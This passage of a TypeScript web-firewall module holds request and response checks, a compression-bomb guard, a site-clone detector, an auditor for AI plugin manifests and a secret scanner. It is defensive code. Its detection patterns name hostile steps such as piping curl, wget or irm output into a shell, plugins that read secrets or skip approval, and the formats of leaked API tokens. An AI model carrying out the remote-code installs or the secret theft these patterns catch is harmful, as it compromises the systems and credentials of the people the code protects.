        const issues = uploadIssues(match[1], input.contentType ?? "", undefined, body);
        if (issues.length) { score += 70; reasons.push(...issues); }
      }
      for (const result of this.imageGuard.inspectDataUris(
          { ip: input.ip, path: input.path, text: body })) {
        if (!result.allow) { score = Math.max(score, result.score);
          reasons.push(...result.reasons.map((r) => "image guard: " + r)); }
      }
    }
    if (input.rawBody && /^image\//i.test(input.contentType ?? "")) {
      const result = this.imageGuard.inspectUpload({ ip: input.ip,
        path: input.path, contentType: input.contentType, bytes: input.rawBody });
      if (!result.allow) { score = Math.max(score, result.score);
        reasons.push(...result.reasons.map((r) => "image guard: " + r)); }
    }
    score = Math.min(score, 100);
    const blockScore = this.options.layer2BlockScore ?? 55;
    const allow = score < blockScore || this.options.mode === "monitor";
    if (!allow) {
      this.alert(`FIREWALL L2 blocked ${input.path ?? ""} from ${input.ip ?? "?"}: ${reasons.join("; ")}`);
    }
    return { allow, layer: 2, score, reasons, status: allow ? undefined : 403 };
  }

  // Layer 3 — identity/session firewall: credentials must travel in headers
  // over TLS, never in URLs (logs/history leak them); unsigned JWTs and
  // duplicate session cookies (fixation/smuggling) are refused.
  layer3(input: { ip?: string; url?: string; secure?: boolean;
    headers?: Record<string, string | string[] | undefined> }): FirewallDecision {
    const reasons: string[] = [];
    let score = 0;
    const url = String(input.url || "/");
    const headers = input.headers ?? {};
    const query = url.split("?")[1] ?? "";
    if (/(?:^|&)(?:api[_-]?key|access[_-]?token|auth[_-]?token|password|secret|session|jwt)=/i.test(query)) {
      reasons.push("credential in URL query string"); score = Math.max(score, 80);
    }
    const auth = String(headers.authorization ?? "");
    if (/^basic\s+/i.test(auth) && !input.secure) {
      reasons.push("Basic auth over plain HTTP"); score = Math.max(score, 65);
    }
    if (auth.length > 8192) { reasons.push("oversized Authorization header"); score = Math.max(score, 70); }
    const bearer = /^bearer\s+([A-Za-z0-9_-]+)\.([A-Za-z0-9_-]*)\.([A-Za-z0-9_-]*)$/i.exec(auth.trim());
    if (bearer) {
      try {
        const header = JSON.parse(Buffer.from(bearer[1], "base64url").toString("utf8"));
        if (String(header.alg ?? "").toLowerCase() === "none" || !bearer[3]) {
          reasons.push("unsigned JWT presented"); score = Math.max(score, 95);
        }
      } catch { reasons.push("unreadable JWT header"); score = Math.max(score, 60); }
    }
    const cookie = String(headers.cookie ?? "");
    const names = cookie.split(";").map((c) => c.split("=")[0]?.trim().toLowerCase()).filter(Boolean);
    const sessionNames = names.filter((n) => /(?:session|sid|auth|token)/.test(n));
    if (new Set(sessionNames).size !== sessionNames.length) {
      reasons.push("duplicate session cookie"); score = Math.max(score, 75);
    }
    const allow = score < 60 || this.options.mode === "monitor";
    if (!allow) this.alert(`FIREWALL L3 blocked identity abuse from ${input.ip ?? "?"}: ${reasons.join("; ")}`);
    return { allow, layer: 3, score, reasons, status: allow ? undefined : 403 };
  }
  // Layer 4 — response/egress firewall: what your site sends back out is
  // sanitised too (CORS wildcard+credentials, open redirects off sensitive
  // pages, banner/version leaks, cacheable secrets).
  layer4(input: { status?: number; path?: string; host?: string;
    requestHeaders?: Record<string, string | string[] | undefined>;
    headers: Record<string, string | string[] | undefined> }):
    { headers: Record<string, string | string[] | undefined>; reasons: string[] } {
    const headers = { ...input.headers };
    const reasons: string[] = [];
    const get = (n: string) => String(headers[n] ?? "");
    if (get("access-control-allow-origin") === "*" &&
        get("access-control-allow-credentials").toLowerCase() === "true") {
      delete headers["access-control-allow-credentials"];
      reasons.push("stripped CORS wildcard+credentials combination");
    }
    const location = get("location");
    if (location && AGENT_SENSITIVE.test(normalizePath(input.path ?? "/"))) {
      try {
        const dest = new URL(location, "http://" + (input.host || "localhost"));
        if (input.host && dest.host.toLowerCase() !== input.host.toLowerCase()) {
          headers.location = "/";
          reasons.push("external redirect from sensitive page rewritten to /");
        }
      } catch { headers.location = "/"; reasons.push("unreadable redirect rewritten to /"); }
    }
    for (const banner of ["server", "x-powered-by", "x-aspnet-version", "x-generator"]) {
      if (headers[banner] !== undefined) { delete headers[banner]; reasons.push("removed " + banner + " banner"); }
    }
    if (headers["set-cookie"] || AGENT_SENSITIVE.test(normalizePath(input.path ?? "/"))) {
      if (!/no-store/i.test(get("cache-control"))) {
        headers["cache-control"] = "no-store";
        reasons.push("sensitive response marked no-store");
      }
    }
    // Cache-poisoning / personalised-response guard: a response produced for
    // a cookie/Authorization request must never be stored by a shared cache,
    // however cacheable the upstream app claims it is.
    const reqHeaders = input.requestHeaders ?? {};
    const personalised = Boolean(reqHeaders.cookie || reqHeaders.authorization);
    const cacheControl = get("cache-control").toLowerCase();
    if (personalised && /(?:public|s-maxage|max-age)/.test(cacheControl) &&
        !/(?:private|no-store|no-cache)/.test(cacheControl)) {
      headers["cache-control"] = "private, no-store";
      reasons.push("personalised response removed from shared cache");
    }
    if (personalised && !/cookie/i.test(get("vary"))) {
      headers.vary = [get("vary"), "Cookie", "Authorization"].filter(Boolean).join(", ");
      reasons.push("added Vary: Cookie, Authorization");
    }
    for (const cacheHeader of ["age", "x-cache", "x-cache-hits", "cf-cache-status"]) {
      if (headers[cacheHeader] !== undefined) delete headers[cacheHeader];
    }
    return { headers, reasons };
  }
}


// ===== SENTINEL GUARD: extra layers on top of the six + AAA =====
// Three gaps a normal WAF/proxy often leaves open, closed here:
//  1. Encoded bodies — gzip/deflate/brotli request bodies were inspected as
//     gibberish, so a compressed payload could walk past every body check
//     (and a compression bomb could expand inside the app). Bodies are now
//     decoded under a hard size + ratio cap and the DECODED bytes inspected;
//     the original bytes are forwarded unchanged.
//  2. Canonicalisation — parameter pollution (duplicate sensitive query
//     keys), fragments/backslashes/bidi controls in URLs, invalid percent
//     encoding, duplicate security headers, multi-range abuse and unknown
//     Expect values are refused before the app can interpret them differently
//     from the firewall (parser-differential attacks).
//  3. Response DLP — text responses are scanned for high-confidence secret
//     leakage (private keys, cloud credentials, database URLs with passwords,
//     env dumps, stack traces, directory listings) and blocked with a generic
//     502. The leaked value is never logged; only the reason + a body hash.
// Plus Clone Guard (below): defensive detection of rebuild/clone-agent abuse
// against your own site/app. Military-grade *style* only — zero-trust,
// fail-closed, least-privilege; not a certification or government approval.
export type SentinelOptions = {
  mode?: "enforce" | "monitor";
  inspectAllWrites?: boolean;        // buffer+inspect every small write body
  maxDecodedBytes?: number;          // decoded request-body cap
  maxCompressionRatio?: number;      // decoded:encoded ratio cap
  maxResponseInspectBytes?: number;  // response DLP scan cap
  allowResponsePaths?: string[];     // paths allowed to return secrets (exports)
  blockStackTraces?: boolean;
};
export function decodeContentEncoding(body: Buffer, header: string | string[] | undefined,
  maxBytes = 1_048_576, maxRatio = 100):
  { ok: boolean; body?: Buffer; encodings: string[]; reasons: string[] } {
  const encodings = String(Array.isArray(header) ? header.join(",") : header ?? "")
    .toLowerCase().split(",").map((e) => e.trim()).filter(Boolean)
    .filter((e) => e !== "identity" && e !== "none");
  if (!encodings.length) return { ok: true, body, encodings, reasons: [] };
  if (encodings.length > 2) {
    return { ok: false, encodings, reasons: ["too many content-encodings"] };
  }
  let current = body;
  // Encodings are listed in the order they were applied; undo in reverse.
  for (const encoding of [...encodings].reverse()) {
    try {
      const opts = { maxOutputLength: maxBytes + 1 };
      if (encoding === "gzip" || encoding === "x-gzip") current = gunzipSync(current, opts);
      else if (encoding === "br") current = brotliDecompressSync(current, opts);
      else if (encoding === "deflate") {
        try { current = inflateSync(current, opts); }
        catch { current = inflateRawSync(current, opts); }
      } else {
        return { ok: false, encodings,
          reasons: ["unsupported content-encoding: " + encoding] };
      }
    } catch {
      return { ok: false, encodings,
        reasons: ["undecodable or oversize " + encoding + " body (compression-bomb guard)"] };
    }
    if (current.length > maxBytes) {
      return { ok: false, encodings,
        reasons: ["decoded body exceeds inspection cap (compression-bomb guard)"] };
    }
  }
  if (body.length > 0 && current.length > 65_536 &&
      current.length / Math.max(body.length, 1) > maxRatio) {
    return { ok: false, encodings,
      reasons: ["compression ratio too high (compression-bomb guard)"] };
  }
  return { ok: true, body: current, encodings, reasons: [] };
}

export function inspectResponseLeak(text: string, blockStackTraces = true):
  { score: number; reasons: string[] } {
  const body = String(text || "").slice(0, 1_048_576);
  const reasons: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score = Math.max(score, points); reasons.push(reason); }
  };
  hit(/-----BEGIN (?:RSA |EC |OPENSSH |PGP )?PRIVATE KEY-----/, 100, "private key in response");
  hit(/\b(?:AKIA|ASIA)[0-9A-Z]{16}\b/, 100, "AWS access key id in response");
  hit(/\b(?:ghp_[A-Za-z0-9]{30,}|github_pat_[A-Za-z0-9_]{30,}|xox[baprs]-[A-Za-z0-9-]{10,}|sk_live_[A-Za-z0-9]{16,}|AIza[0-9A-Za-z_-]{30,})\b/,
    100, "live API token in response");
  hit(/\b(?:glpat-[A-Za-z0-9_-]{20,}|gho_[A-Za-z0-9]{30,}|ghu_[A-Za-z0-9]{30,}|ghs_[A-Za-z0-9]{30,}|ghr_[A-Za-z0-9]{30,}|npm_[A-Za-z0-9]{30,}|pypi-[A-Za-z0-9_-]{30,}|dckr_pat_[A-Za-z0-9_-]{20,}|SG\.[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{20,}|sk-(?:proj|ant)-[A-Za-z0-9_-]{20,}|hf_[A-Za-z0-9]{30,}|AKIA[0-9A-Z]{16})\b/,
    100, "provider API token in response");
  hit(/\b(?:Bearer\s+[A-Za-z0-9._-]{24,}|Basic\s+[A-Za-z0-9+/=]{24,})\b/,
    90, "authorization credential in response");
  hit(/\beyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\b/,
    90, "JWT in response");
  hit(/\b[a-z][a-z0-9+.-]*:\/\/[^\s"'/:@]+:[^\s"'@/]+@/i,
    90, "URL with embedded password in response");
  hit(/\b(?:postgres(?:ql)?|mysql|mongodb(?:\+srv)?|redis|amqp):\/\/[^\s"']+:[^\s"'@]+@/i,
    100, "database URL with password in response");
  hit(/(?:^|\n)\s*(?:AWS_SECRET_ACCESS_KEY|DATABASE_URL|CLIENT_SECRET|API_SECRET|PRIVATE_KEY|JWT_SECRET|SESSION_SECRET)\s*=\s*\S+/,
    100, "environment secret assignment in response");
  hit(/<title>\s*Index of \//i, 80, "directory listing in response");
  if (blockStackTraces) {
    hit(/Traceback \(most recent call last\)|Fatal error:.*\bin\s+\/[^\s]+\.php|Stack trace:\s*\n#0\s/i,
      80, "stack trace in response");
    hit(/\bat\s+[\w$.<>]+\s+\((?:\/home\/|\/var\/www\/|\/srv\/|[A-Za-z]:\\)[^\s)]+:\d+:\d+\)/,
      80, "server file path + stack frame in response");
    hit(/SQLSTATE\[\w+\].*(?:SELECT|INSERT|UPDATE|DELETE)\s/i, 80,
      "database error with query in response");
  }
  return { score, reasons };
}

const SENTINEL_SENSITIVE_QUERY = new Set(["id", "user", "userid", "user_id", "account",
  "accountid", "role", "admin", "is_admin", "redirect", "next", "url", "callback",
  "return", "returnurl", "token", "api_key", "apikey", "password", "email", "amount",
  "price", "total", "quantity", "qty"]);
export class SentinelGuard {
  private options: SentinelOptions;
  private alert: Alert;
  private counts = { requestDenied: 0, responseBlocked: 0, decoded: 0, skippedLarge: 0 };
  constructor(options: SentinelOptions = {},
    alert: Alert = (m) => console.warn("[sentinel]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private enforce() { return this.options.mode !== "monitor"; }

  decideRequest(input: { ip?: string; method?: string; url?: string;
    headers?: Record<string, string | string[] | undefined>;
    rawHeaders?: string[] }):
    { allow: boolean; status?: number; reasons: string[] } {
    const reasons: string[] = [];
    const url = String(input.url || "/");
    const headers = input.headers ?? {};
    if (url.includes("#")) reasons.push("fragment in request URL");
    if (url.includes("\\")) reasons.push("backslash in request URL");
    if (/[\u0000-\u001f\u007f\u202a-\u202e\u2066-\u2069]/.test(url)) {
      reasons.push("control/bidi character in URL");
    }
    if (/%u[0-9a-f]{4}/i.test(url)) reasons.push("legacy %u encoding in URL");
    if (/%(?:c0|c1)%[89ab][0-9a-f]/i.test(url)) reasons.push("overlong UTF-8 encoding in URL");
    if (/%(?![0-9a-f]{2})/i.test(url)) reasons.push("invalid percent encoding in URL");
    // Parameter pollution: the firewall may read the first value while the
    // app reads the last (or vice versa) — refuse duplicates of sensitive keys.
    const query = url.split("?")[1] ?? "";
    if (query) {
      const seen = new Map<string, string>();
      for (const pair of query.split("&")) {
        const eq = pair.indexOf("=");
        const key = (eq < 0 ? pair : pair.slice(0, eq)).toLowerCase();
        const value = eq < 0 ? "" : pair.slice(eq + 1);
        let decodedKey = key;
        try { decodedKey = decodeURIComponent(key.replace(/\+/g, " ")).toLowerCase(); } catch { /* keep */ }
        if (SENTINEL_SENSITIVE_QUERY.has(decodedKey) && seen.has(decodedKey) &&
            seen.get(decodedKey) !== value) {
          reasons.push("duplicate sensitive query parameter: " + decodedKey);
          break;
        }
        seen.set(decodedKey, value);
      }
    }
    const range = String(headers.range ?? "");
    if (range && (range.split(",").length > 8 || !/^bytes=[\d,\-\s]+$/i.test(range))) {
      reasons.push("abusive Range header");
    }
    const expect = String(headers.expect ?? "").toLowerCase();
    if (expect && expect !== "100-continue") reasons.push("unsupported Expect header");
    if (input.rawHeaders) {
      const counts = new Map<string, number>();
      for (let i = 0; i < input.rawHeaders.length; i += 2) {
        const name = String(input.rawHeaders[i]).toLowerCase();
        counts.set(name, (counts.get(name) ?? 0) + 1);
      }
      for (const name of ["content-type", "authorization", "origin",
          "transfer-encoding", "content-encoding", "expect", "range"]) {
        if ((counts.get(name) ?? 0) > 1) reasons.push("duplicate " + name + " header");
      }
    }
    if (!reasons.length) return { allow: true, reasons };
    this.counts.requestDenied++;
    this.alert(`SENTINEL blocked canonicalisation abuse from ${input.ip ?? "?"}: ${reasons.join("; ")}`);
    return { allow: !this.enforce(), status: 400, reasons };
  }

  // Returns block=true when the response must not reach the visitor.
  decideResponse(input: { path?: string; status?: number; bodyText: string }):
    { block: boolean; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    const allowed = (this.options.allowResponsePaths ?? [])
      .some((prefix) => path.startsWith(normalizePath(prefix)));
    if (allowed) return { block: false, score: 0, reasons: [] };
    const leak = inspectResponseLeak(input.bodyText,
      this.options.blockStackTraces !== false);
    if (leak.score < 80) return { block: false, score: leak.score, reasons: leak.reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(input.bodyText).digest("hex").slice(0, 12);
    this.alert(`SENTINEL response DLP ${this.enforce() ? "blocked" : "(monitor) would block"} ` +
      `${path} status ${input.status ?? "?"}: ${leak.reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.enforce(), score: leak.score, reasons: leak.reasons };
  }
  noteDecoded() { this.counts.decoded++; }
  noteSkippedLarge() { this.counts.skippedLarge++; }
}

// ===== CLONE GUARD: anti-rebuild/clone-agent defence (original Xgo) =====
// Tools in the "show it an app, an AI rebuilds it" family (e.g. Craft
// Anything-style study→build→likeness-score loops) are legitimate on your
// OWN work, but the same loop pointed at someone else's site/app harvests
// screenshots at several widths, design tokens, assets, fonts, links and
// form outlines, then iterates until the copy matches. This guard defends
// YOUR site/app against that pattern and audits AI-plugin manifests before
// you install them. It copies no app, clones nothing, and never attacks the
// tool — it only watches traffic arriving at your own proxy and scores
// manifests you hand it. Legitimate own-work rebuilds: allowlist your IP /
// use monitor mode / set cloneGuard.allowPaths for your own agent endpoints.
export type CloneGuardOptions = {
  mode?: "enforce" | "monitor";
  allowPaths?: string[];
  blockScore?: number;
};
export function inspectClonePayload(text: string): { score: number; reasons: string[] } {
  const body = String(text || "").slice(0, 262_144);
  const lower = body.toLowerCase();
  const reasons: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(lower)) { score += points; reasons.push(reason); }
  };
  hit(/\b(?:clone|copy|recreate|rebuild|replicate|carbon[- ]copy|pixel[- ]perfect)\b[^.\n]{0,80}\b(?:website|site|app|game|ui|interface|page|design)\b/,
    45, "clone/rebuild request");
  hit(/\b(?:likeness|similarity|visual[- ]diff|ssim)\b[^.\n]{0,40}\b(?:score|percent|%|threshold|loop|round)/,
    35, "likeness-score refinement loop");
  hit(/\b(?:extract|harvest|scrape|download|rip)\b[^.\n]{0,60}\b(?:assets?|fonts?|icons?|images?|css|design tokens?|source code|html)\b/,
    40, "asset/design extraction request");
  hit(/\b(?:decompile|reverse[- ]engineer|unpack|deobfuscate)\b/, 40,
    "decompile/reverse-engineer request");
  hit(/\b(?:bypass|circumvent|remove|strip)\b[^.\n]{0,50}\b(?:paywall|licen[cs]e|copyright|watermark|drm|login wall|access control)\b/,
    55, "licence/paywall bypass request");
  hit(/\b(?:impersonate|pass off|pretend to be)\b[^.\n]{0,50}\b(?:brand|company|app|site|official)\b/,
    45, "impersonation request");
  hit(/\b(?:study|capture|screenshot)\b[^.\n]{0,60}\b(?:1440|768|390|three widths|desktop.{0,20}tablet.{0,20}phone)\b/,
    30, "multi-width study/capture pattern");
  return { score: Math.min(score, 100), reasons };
}
// Audit an AI plugin / MCP / skill manifest (JSON or text) BEFORE installing:
// excessive permissions, shell+network+secrets together, remote code,
// unpinned installs and auto-run hooks are how a "helpful plugin" becomes a
// back door. Returns issues only; nothing is executed or fetched.
export function auditPluginManifest(text: string):
  { ok: boolean; score: number; issues: string[] } {
  const body = String(text || "").slice(0, 262_144);
  const lower = body.toLowerCase();
  const issues: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, issue: string) => {
    if (pattern.test(lower)) { score += points; issues.push(issue); }
  };
  hit(/"(?:shell|exec|bash|terminal|run_command|command_execution)"\s*:\s*true|permission[s]?"?\s*[:=][^\n]{0,80}\b(?:shell|exec)\b/,
    25, "plugin requests shell/command execution");
  hit(/"(?:network|internet|fetch|http)"\s*:\s*true|permission[s]?"?\s*[:=][^\n]{0,80}\b(?:network|internet)\b/,
    15, "plugin requests network access");
  hit(/"(?:filesystem|file_write|write_files|full_disk)"\s*:\s*true|permission[s]?"?\s*[:=][^\n]{0,80}\b(?:filesystem|file[- ]write)\b/,
    20, "plugin requests broad file access");
  hit(/\b(?:api[_-]?key|secret|token|password|credential)s?\b[^\n]{0,40}\benv(?:ironment)?\b|process\.env/,
    20, "plugin reads secrets/environment");
  hit(/curl[^\n|]{0,120}\|\s*(?:bash|sh)\b|wget[^\n|]{0,120}\|\s*(?:bash|sh)\b|irm[^\n|]{0,120}\|\s*iex\b/,
    60, "install pipes remote code into a shell");
  hit(/https?:\/\/[^\s"']+\.(?:sh|ps1|exe|dll|msi|dmg)\b/, 35,
    "plugin downloads executable/remote code");
  hit(/"(?:auto[_-]?run|run[_-]?on[_-]?install|postinstall|preinstall|hooks?)"\s*:/,
    25, "plugin auto-runs code on install/start");
  hit(/\b(?:latest|@latest|\*)\b[^\n]{0,30}\b(?:version|dependency|package)\b|"(?:version|dependencies)"[^\n]{0,60}"(?:\*|latest)"/,
    15, "unpinned dependency/version (supply-chain risk)");
  hit(/--yes\b|skip[_ ]?(?:confirmation|approval|prompt)|auto[_-]?approve/,
    20, "plugin skips confirmation/approval prompts");
  hit(/\b(?:clone|copy|rebuild|recreate)\b[^\n]{0,60}\b(?:any|every|website|app|game)\b/,
    20, "plugin purpose is cloning/rebuilding other apps — use only on your own work or with permission");
  score = Math.min(score, 100);
  return { ok: score < 50, score, issues };
}
export class CloneGuard {
  private options: CloneGuardOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0 };
  constructor(options: CloneGuardOptions = {},
    alert: Alert = (m) => console.warn("[clone-guard]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  decide(input: { ip?: string; path?: string; bodyText?: string }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if ((this.options.allowPaths ?? [])
        .some((prefix) => path.startsWith(normalizePath(prefix)))) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    const result = inspectClonePayload(input.bodyText ?? "");
    const blockScore = this.options.blockScore ?? 55;
    if (result.score < blockScore) {
      this.counts.allowed++;
      return { allow: true, score: result.score, reasons: result.reasons };
    }
    this.counts.denied++;
    this.alert(`CLONE GUARD blocked rebuild/clone attempt on ${path} from ` +
      `${input.ip ?? "?"} (score ${result.score}): ${result.reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403,
      score: result.score, reasons: result.reasons };
  }
}

// ===== SECRET + SHELL GUARD: TruffleHog-style exposure / reverse shells =====
// Defensive, own-site only. TruffleHog-type scanners find secrets that have
// already leaked into code, logs, backups and responses; this layer stops
// your own proxy serving or accepting them, blocks secret-file hunting, and
// blocks reverse-shell / remote-code payloads aimed at your app. It never
// scans other people's systems, verifies stolen credentials, opens shells,
// or logs a secret value — findings carry only a type, line and short hash.
export type SecretShellOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];          // own security-tool endpoints, exact prefixes
  allowResponsePaths?: string[];  // genuine secret-export endpoints
  // Gitleaks-style tuning for your own code: narrow allowlists only.
  allowlistRegexes?: string[];    // regexes matching known fake/example values
  allowlistPaths?: string[];      // regexes matching paths to skip when scanning
  stopwords?: string[];           // words marking a value as fake/example
  baselineFingerprints?: string[];// known findings to suppress by fingerprint
  doubleScan?: boolean;           // second pass: encoded/split secrets (default on)
};
export type SecretScanOptions = {
  path?: string;
  allowlistRegexes?: string[];
  allowlistPaths?: string[];
  stopwords?: string[];
  baselineFingerprints?: string[];
  entropyThreshold?: number;
  doubleScan?: boolean;
};
const SECRET_PATTERNS: [RegExp, string][] = [
  [/-----BEGIN (?:RSA |EC |OPENSSH |PGP |ENCRYPTED )?PRIVATE KEY-----/, "private key"],
  [/\b(?:AKIA|ASIA)[0-9A-Z]{16}\b/, "AWS access key id"],
  [/\b(?:ghp_|gho_|ghu_|ghs_|ghr_)[A-Za-z0-9]{30,}\b|github_pat_[A-Za-z0-9_]{30,}/, "GitHub token"],
  [/\bglpat-[A-Za-z0-9_-]{20,}\b/, "GitLab token"],
  [/\bxox[baprs]-[A-Za-z0-9-]{10,}\b/, "Slack token"],
  [/\b(?:sk_live_|rk_live_|whsec_)[A-Za-z0-9]{16,}\b/, "Stripe live secret"],
  [/\bAIza[0-9A-Za-z_-]{30,}\b/, "Google API key"],
  [/\bSG\.[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{20,}\b/, "SendGrid API key"],
  [/\bsk-(?:proj|ant)-[A-Za-z0-9_-]{20,}\b/, "AI provider API key"],
  [/\b(?:npm_|pypi-|hf_)[A-Za-z0-9_-]{30,}\b|\bdckr_pat_[A-Za-z0-9_-]{20,}\b/, "package/registry token"],
  [/\b[a-z][a-z0-9+.-]*:\/\/[^\s"'/:@]+:[^\s"'@/]+@/i, "URL with embedded password"],
  [/\beyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\b/, "JWT"],
];
function shannonEntropy(value: string): number {
  const counts = new Map<string, number>();
  for (const c of value) counts.set(c, (counts.get(c) ?? 0) + 1);
  let entropy = 0;
  for (const n of counts.values()) {
    const p = n / value.length;
    entropy -= p * Math.log2(p);
  }
  return entropy;
}
const PLACEHOLDER = /^(?:example|sample|placeholder|changeme|change-me|your[-_]|xxx+|test|demo|redacted|none|null|undefined|\$\{|<)/i;
// Double security: secrets are often smuggled encoded — base64, hex,
// URL-encoding, or split with separators/spaces — so a plain pattern scan
// walks straight past them. The second pass decodes those forms (bounded,
// own text only) and rescans. Findings stay redacted.
export function encodedSecretVariants(text: string): string[] {
  const body = String(text || "").slice(0, 262_144);
  const variants: string[] = [];
  const push = (value: string) => {
    const clean = value.replace(/[^\x09\x0a\x0d\x20-\x7e]/g, "");
    if (clean.length >= 8 && clean !== body && !variants.includes(clean)) {
      variants.push(clean.slice(0, 262_144));
    }
  };
  try { push(decodeURIComponent(body)); } catch { /* keep */ }
  push(body.replace(/\\u([0-9a-f]{4})/gi,
    (_m, hex) => String.fromCharCode(parseInt(hex, 16))));
  push(body.replace(/\\x([0-9a-f]{2})/gi,
    (_m, hex) => String.fromCharCode(parseInt(hex, 16))));
  // Split secrets: "ghp_ A1b2 C3d4 ..." / "g.h.p_..." separator removal.
  push(body.replace(/\b(?:[A-Za-z0-9_][\s.\-]){7,}[A-Za-z0-9_]\b/g,
    (run) => run.replace(/[\s.\-]/g, "")));
  push(body.replace(/([A-Za-z0-9_])[\s.\-]{1,3}(?=[A-Za-z0-9_])/g, "$1"));
  // Base64 / base64url blobs.
  for (const match of body.matchAll(/[A-Za-z0-9+/=_-]{16,}/g)) {
    const token = match[0];
    if (variants.length >= 24) break;
    try {
      const decoded = Buffer.from(
        token.replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8");
      if (/^[\x09\x0a\x0d\x20-\x7e]+$/.test(decoded)) push(decoded);
    } catch { /* not base64 */ }
  }
  // Hex blobs.
  for (const match of body.matchAll(/\b[0-9a-fA-F]{32,}\b/g)) {
    if (variants.length >= 32) break;
    try {
      const decoded = Buffer.from(match[0], "hex").toString("utf8");
      if (/^[\x09\x0a\x0d\x20-\x7e]+$/.test(decoded)) push(decoded);
    } catch { /* not hex */ }
  }
  return variants;
}
// Scan text you own (code, config, logs, a response) for exposed secrets,
// Gitleaks-style: provider rules + keyword/entropy generic rule, narrow
// allowlists (regex/path/stopwords), and fingerprint baselines so known
// false positives stay suppressed without hiding new secrets. Returns
// redacted findings only: type + line + hash + fingerprint, never the value.
export function scanForSecrets(text: string, options: SecretScanOptions = {}):
  { ok: boolean; findings: { type: string; line: number; hash: string;
    fingerprint: string }[] } {
  const body = String(text || "").slice(0, 1_048_576);
  const findings: { type: string; line: number; hash: string;
    fingerprint: string }[] = [];
  const compile = (patterns?: string[]) => (patterns ?? []).flatMap((pattern) => {
    try { return [new RegExp(pattern, "i")]; } catch { return []; }
  });
  const allowRegexes = compile(options.allowlistRegexes);
  const allowPaths = compile(options.allowlistPaths);
  if (options.path && allowPaths.some((re) => re.test(options.path!))) {
    return { ok: true, findings };
  }
  const stopwords = (options.stopwords ?? []).map((w) => w.toLowerCase());
  const baseline = new Set(options.baselineFingerprints ?? []);
  const suppressedHashes = new Set<string>();
  const add = (type: string, value: string, index: number) => {
    const line = body.slice(0, index).split("\n").length;
    const hash = createHash("sha256").update(value).digest("hex").slice(0, 12);
    // Gitleaks-style fingerprint: file:rule:line, hashed so no value leaks.
    const fingerprint = createHash("sha256")
      .update(`${options.path ?? ""}:${type}:${line}:${hash}`)
      .digest("hex").slice(0, 16);
    if (baseline.has(fingerprint)) { suppressedHashes.add(hash); return; }
    if (type.endsWith(" (encoded)") && suppressedHashes.has(hash)) return;
    if (allowRegexes.some((re) => re.test(value))) return;
    if (stopwords.some((w) => value.toLowerCase().includes(w))) return;
    findings.push({ type, line, hash, fingerprint });
  };
  for (const [pattern, type] of SECRET_PATTERNS) {
    const global = new RegExp(pattern.source, pattern.flags.includes("g")
      ? pattern.flags : pattern.flags + "g");
    for (const match of body.matchAll(global)) {
      add(type, match[0], match.index ?? 0);
      if (findings.length >= 50) break;
    }
  }
  // Generic keyword + entropy rule (Gitleaks "generic-api-key" style).
  const assignment = /\b(?:api[_-]?key|secret|token|password|passwd|private[_-]?key|access[_-]?key|client[_-]?secret|auth)\b\s*[:=]\s*["']?([A-Za-z0-9+/=_-]{16,})["']?/gi;
  for (const match of body.matchAll(assignment)) {
    const value = match[1];
    if (PLACEHOLDER.test(value)) continue;
    if (shannonEntropy(value) >= (options.entropyThreshold ?? 3.5) &&
        /[A-Za-z]/.test(value) && /[0-9]/.test(value)) {
      add("high-entropy secret assignment", value, match.index ?? 0);
    }
  }
  // Second pass (double security): encoded/split forms of the same secrets.
  if (options.doubleScan !== false) {
    for (const variant of encodedSecretVariants(body)) {
      for (const [pattern, type] of SECRET_PATTERNS) {
        // Encoded/split forms may glue to neighbouring text: no \b needed.
        const loose = new RegExp(pattern.source.replace(/\\b/g, ""), pattern.flags);
        const match = loose.exec(variant);
        if (match) add(type + " (encoded)", match[0], 0);
      }
      if (findings.length >= 50) break;
    }
  }
  const seen = new Set<string>();
  const unique = findings.filter((f) => {
    const key = f.type.replace(" (encoded)", "") + ":" + f.hash;
    if (seen.has(key)) return false;
    seen.add(key);
    return true;
  });
  return { ok: unique.length === 0, findings: unique };
}
// Audit a .gitleaks.toml you are about to use on your own repo: default rules
// extended, allowlists kept narrow, redaction on. A broad allowlist is how
// a scanner becomes decoration. Returns issues only; nothing is executed.
export function auditGitleaksConfig(text: string):
  { ok: boolean; score: number; issues: string[] } {
  const body = String(text || "").slice(0, 262_144);
  const lower = body.toLowerCase();
  const issues: string[] = [];
  let score = 0;
  const hit = (condition: boolean, points: number, issue: string) => {
    if (condition) { score += points; issues.push(issue); }
  };
  hit(!/\[extend\][^\[]*usedefault\s*=\s*true/.test(lower), 30,
    "extend.useDefault is not true — built-in provider rules may be missing");
  hit(/regexes\s*=\s*\[[^\]]*(?:"\.\*"|'\.\*'|"\.\+"|"\[\^"\]\*")/.test(lower), 60,
    "allowlist regex matches everything — scanner would find nothing");
  hit(/paths\s*=\s*\[[^\]]*(?:"\.\*"|'\.\*')/.test(lower), 50,
    "allowlist path matches every file");
  hit(/stopwords\s*=\s*\[[^\]]*"(?:a|e|key|token|secret|password)"/.test(lower), 40,
    "stopword is so common it will hide real secrets");
  hit(!/redact/.test(lower), 15,
    "no redaction mentioned — keep --redact on so reports never print secrets");
  hit(/\[\[rules\]\][^\[]*regex\s*=\s*"\.\*"/.test(lower), 40,
    "custom rule regex matches everything (noise / denial of the scan)");
  score = Math.min(score, 100);
